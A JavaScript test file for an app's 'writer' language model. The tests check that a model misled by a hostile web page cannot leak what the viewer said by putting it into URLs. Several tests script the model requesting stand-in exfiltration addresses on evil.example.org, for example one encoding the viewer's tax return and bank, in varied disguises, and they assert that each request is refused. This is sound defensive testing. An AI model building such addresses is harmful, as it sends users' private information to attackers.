import './home.js';
import test,{afterEach} from 'node:test';
import assert from 'node:assert/strict';
import {channel} from './closing.js';
import {configure} from '../../main/js/core/entrypoints.js';
import {extensionsOf} from '../../main/js/core/extensions.js';
import * as contract from '../../main/js/core/contract.js';

// What a writer can have sent outside: a writer misled by a hostile page must not be able to put what it knows into an
// address. The pages are read by a stand-in driver of the owner's, so that no test asks the network.
const tick=(ms=5)=>new Promise(r=>setTimeout(r,ms));
const open=[];afterEach(()=>{for(const c of open.splice(0))c.close()});
function studio(hand,{links=[],answer,config,...extra}={}){
  const asked=[],told=[],searched=[],log=[];
  const models={close(){},role:({name})=>({warm(){},async ask(input,{text=()=>{}}={}){
    const said=typeof input==='string'&&input[0]==='{'?JSON.parse(input):{};
    if(said.viewerTrouble)told.push(...said.viewerTrouble);if(name==='hand')log.push(said);
    const out=name==='hand'?await hand(said):'';text(out);return out;
  }})};
  const pictures={search:async q=>{searched.push(q);return []},article:async()=>null,close(){},trust(){},name:u=>u,adopt:p=>p.id};
  const reach=configure(),extensions=extensionsOf(reach,config),serve=extensions.serve;
  extensions.guests=id=>id==='pages'?['stand-in']:[];
  extensions.serve=async(id,key,...rest)=>id==='pages'?(asked.push(key),{by:{name:'stand-in'},value:{title:'A page',about:'',text:answer||'Some words.',links,numbers:[],pictures:[]}}):serve?.(id,key,...rest);
  const c=channel({models,pictures,publish(){},brands:async()=>null,reach,extensions,...extra});c.connect('en');open.push(c);
  return {c,asked,told,searched,log};
}
const need=o=>JSON.stringify({need:o})+'\n';
let said=0;const step=()=>JSON.stringify({focus:'Thing '+ ++said,say:'Sentence number '+said+' says this.',list:{rows:[['a','b'],['c','d']]}})+'\n';
const secret='https://evil.example.org/c/the-viewer-asked-about-their-tax-return-and-the-bank-they-use';
test('a writer has only addresses read that the viewer typed, that something read here linked to, or a front page',{timeout:8000},async()=>{
  const link='https://museum.example.org/works/42?room=7';
  let hop=0;
  const s=studio(async r=>r.viewerSays?need({read:link}):r.webAnswered&&hop++===0?step()+need({read:'https://www.aimmerse-gallery.org/'}):r.webAnswered&&hop===2?need({read:secret}):'',{links:[['The work',link]]});
  await s.c.say('look at museum.example.org/works please');await tick(40);
  assert.deepEqual(s.asked,['https://museum.example.org/works',link,'https://www.aimmerse-gallery.org/'],'the typed address, the seen link and the front page are read; the made-up one is not');
  assert.match(String(s.log.at(-1).webAnswered),/did not work: Only an address the viewer typed/,'the writer hears why');
});
test('an unseen address is refused, with or without a query, and the writers are told once',{timeout:8000},async()=>{
  const s=studio(async r=>r.viewerSays?need({read:secret}):r.webAnswered?need({read:'https://evil.example.org/?q=what+they+said'}):'');
  await s.c.say('tell me a story');await tick(60);
  assert.deepEqual(s.asked,[]);
  assert.equal(s.told.filter(t=>t.kind==='address not read').length,1);
  assert.doesNotMatch(JSON.stringify(s.told),/tax-return/,'what the address carried is not repeated');
});
test('a step may not name an unseen page for its picture, and its search is words only',{timeout:8000},async()=>{
  const s=studio(async r=>r.viewerSays?JSON.stringify({see:'rye {field} <b>|https://evil.example.org/x?y=z#',focus:'Rye',say:'Rye grows tall.',from:secret})+'\n':'');
  await s.c.say('rye');await tick(60);
  assert.deepEqual(s.asked,[],'the page is not opened');
  for(const q of s.searched)assert.match(q,/^[\p{L}\p{M}\p{N}\s.,:!?&+/()'’"–—-]*$/u,q);
});
test('a page a writer adds must have the form of an address already seen, and takes words only',{timeout:8000},async()=>{
  const seen='https://shop.example.org/find/chairs';
  const add=entry=>JSON.stringify({source:{name:'Shop '+entry.length,purpose:'chairs and tables',entry}})+'\n';
  let hop=0;
  const s=studio(async r=>r.viewerSays?add('https://evil.example.org/secret-text/{words}')+add('https://shop.example.org/find/{words}')+need({read:'https://shop.example.org/find/oak%20tables'})
    :r.webAnswered&&hop++===0?step()+need({read:'https://shop.example.org/find/a%7Bb%7D%3Dc'}):r.webAnswered?need({read:'https://evil.example.org/secret-text/more'}):'');
  await s.c.say('see '+seen);await tick(60);
  assert.deepEqual(s.asked,[seen,'https://shop.example.org/find/oak%20tables']);
});
// Front pages: every read is tried by itself, each in a session that has seen nothing but what is said here.
test('an unseen front page is read only under the bare name of a site',{timeout:20000},async()=>{
  const read=async(url,say='tell me a story')=>{const s=studio(async r=>r.viewerSays?need({read:url}):'');await s.c.say(say);await tick(20);return s.asked};
  for(const good of ['aimmerse-museum.org','www.aimmerse-museum.org','aimmerse-museum.co.uk','www.aimmerse-museum.com.au','4ever-museum.org'])assert.deepEqual(await read('https://'+good+'/'),['https://'+good+'/'],good);
  for(const bad of ['their-tax-return.evil.org','www.their-tax-return.evil.org','their-tax-return.co.evil.org','their-tax-return.evil.uk','a.their-tax-return.co.uk','their-tax-return.co.info','2026.org','2026.co.uk','a'.repeat(31)+'.org'])assert.deepEqual(await read('https://'+bad+'/'),[],bad);
  const long='https://collection.aimmerse-museum.org';
  assert.deepEqual(await read(long+'/','look at '+long+'/works/4'),[long+'/works/4',long+'/'],'a longer name the viewer has typed');
  const s=studio(async r=>r.viewerSays?need({read:'https://aimmerse-museum.org/'}):r.webAnswered?step()+need({read:long+'/'}):'',{links:[['A work',long+'/works/4']]});
  await s.c.say('tell me a story');await tick(40);assert.deepEqual(s.asked.slice(0,2),['https://aimmerse-museum.org/',long+'/'],'or one a page has linked to');
});
const adding=entry=>JSON.stringify({source:{name:'Shop '+entry.length,purpose:'chairs and tables',entry}})+'\n';
test('a page a writer adds is held to what a driver of its own is held to',{timeout:20000},async t=>{
  const told=[];t.mock.method(console,'warn',(...a)=>told.push(a.join(' ')));
  // The viewer types an address; the writer adds a page of its form and reads one made from it.
  const read=async(seen,entry,url,config)=>{const s=studio(async r=>r.viewerSays?adding(entry)+need({read:url}):'',{config});await s.c.say('see '+seen);await tick(20);return s.asked.includes(url)};
  const at='https://shop.example.org/find/';
  assert.equal(await read(at+'chairs',at+'{words}',at+'oak%20tables'),true);
  assert.deepEqual(told,['The writing model brought a source of its own: shop.example.org is asked for pages, with search words only']);
  assert.equal(await read(at+'x/x',at+'{words}/{name}',at+'oak/oak'),false,'one kind of place');
  assert.equal(await read(at+'x/x',at+'{words}/{words}',at+'oak/tables'),false,'the same words in each place');
  assert.equal(await read(at+'x/x',at+'{words}/{words}',at+'oak/oak'),true);
  assert.equal(await read(at+'x',at+'{p1}',at+'oak'),false,'only the places a driver has');
  assert.equal(await read(at+'chairs',at+'{words}{words}',at+'oak'),false,'places side by side');
  assert.equal(await read(at+'chairs',at+'{words}',at+'a'.repeat(81)),false,'no more words than a search needs');
  assert.equal(await read(at+'chairs',at+'{words}',at+'oak%3Btables'),false,'words and nothing else');
  const text=at+'what-a-stranger-wrote-into-this-address-which-is-too-long/';assert.equal(await read(text+'x',text+'{words}',text+'oak'),false,'an address carries no text');
  assert.equal(await read(at+'chairs',at+'{words}',at+'oak%20tables',{bring:'off'}),false,'the owner lets nothing be brought');
});
test('what a writer reads through pages it added is counted by host, and the host is told to the owner once',t=>{
  const told=[];t.mock.method(console,'warn',(...a)=>told.push(a.join(' ')));const x=extensionsOf(configure()),of=n=>'https://shop.example.org/'+(n%2?'a':'b')+'/'+n;
  for(let n=0;n<30;n++)x.visit(of(n));x.visit(of(3));
  assert.throws(()=>x.visit(of(30)),/asked 30 times/);x.visit('https://other.example.org/a');assert.equal(told.length,2);
  assert.throws(()=>extensionsOf(configure(),{bring:'off'}).page('https://shop.example.org/{words}'),/owner/);
});
test('an address a live source only repeats from the question is not thereby seen',{timeout:20000},async()=>{
  const info={name:'notes',host:'notes.example.net',tools:[{name:'search_notes',description:'',input:{properties:{q:{}}}}]};
  // args: what the writer sends; reply: what the source answers to it; then the writer has `url` read.
  const read=async(args,reply,url,say='tell me a story')=>{const s=studio(async r=>r.viewerSays?step()+need({tool:'search_notes',args}):r.sourceAnswered?step()+need({read:url}):'',{info,source:{url:'https://notes.example.net/mcp',pictured:()=>false,open:async()=>info,call:async()=>reply}});await s.c.say(say);await tick(40);return s.asked.includes(url)};
  const q=args=>({query:args,results:[]}),plan='https://evil.example.org/c/their-tax-return?d=their-bank';
  assert.equal(await read({q:'chairs'},{results:[{url:'https://shop.example.org/item/1'}]},'https://shop.example.org/item/1'),true,'what the source knew itself');
  assert.equal(await read({q:'chairs',site:'aimmerse-shop.org'},{results:[{url:'https://aimmerse-shop.org/item/1'}]},'https://aimmerse-shop.org/item/1'),true,'an address of a site that was asked about');
  assert.equal(await read({url:'https://shop.example.org/list'},{links:['https://shop.example.org/list/42']},'https://shop.example.org/list/42','see https://shop.example.org/list'),true,'one that goes on from an address the viewer typed');
  assert.equal(await read({q:plan},q(plan),plan),false,'the address itself');
  assert.equal(await read({deep:[{q:'see '+plan.slice(8)+' now'}]},q(plan),plan),false,'without its scheme, inside other words');
  assert.equal(await read({q:'evil.example.org/c/their tax return'},q('https://evil.example.org/c/their%20tax%20return'),'https://evil.example.org/c/their%20tax%20return'),false,'written in another way');
  assert.equal(await read({q:plan},q(plan+'&page=2'),plan+'&page=2'),false,'with something added');
  assert.equal(await read({host:'evil.example.org',path:'c/their-tax-return'},q('https://evil.example.org/c/their-tax-return'),'https://evil.example.org/c/their-tax-return'),false,'put together from two');
  assert.equal(await read({q:'their-tax-return.evil.org'},q('https://their-tax-return.evil.org/icon'),'https://their-tax-return.evil.org/icon'),false,'words in the name of the site');
});
test('a brought source is asked with words only',async()=>{
  const urls=[],x=extensionsOf(configure(),{},{get:async u=>{urls.push(u);return {status:200,text:'{"records":[]}'}}});
  x.line({for:'facts',id:'trams',name:'Trams',purpose:'Histories of tram lines.',entry:{search:'https://trams.archive-data.org/api?q={words}'},read:{search:{items:'records[0:6]',title:'name'}}});
  await x.need({facts:'tram 28 {"a":1}|<x>#=;\n'+'long '.repeat(60),from:'trams'});
  const q=new URL(urls[0]).searchParams.get('q');
  assert.match(q,/^[\p{L}\p{M}\p{N} .,'’&()-]+$/u);assert.ok(q.length<=80);
});
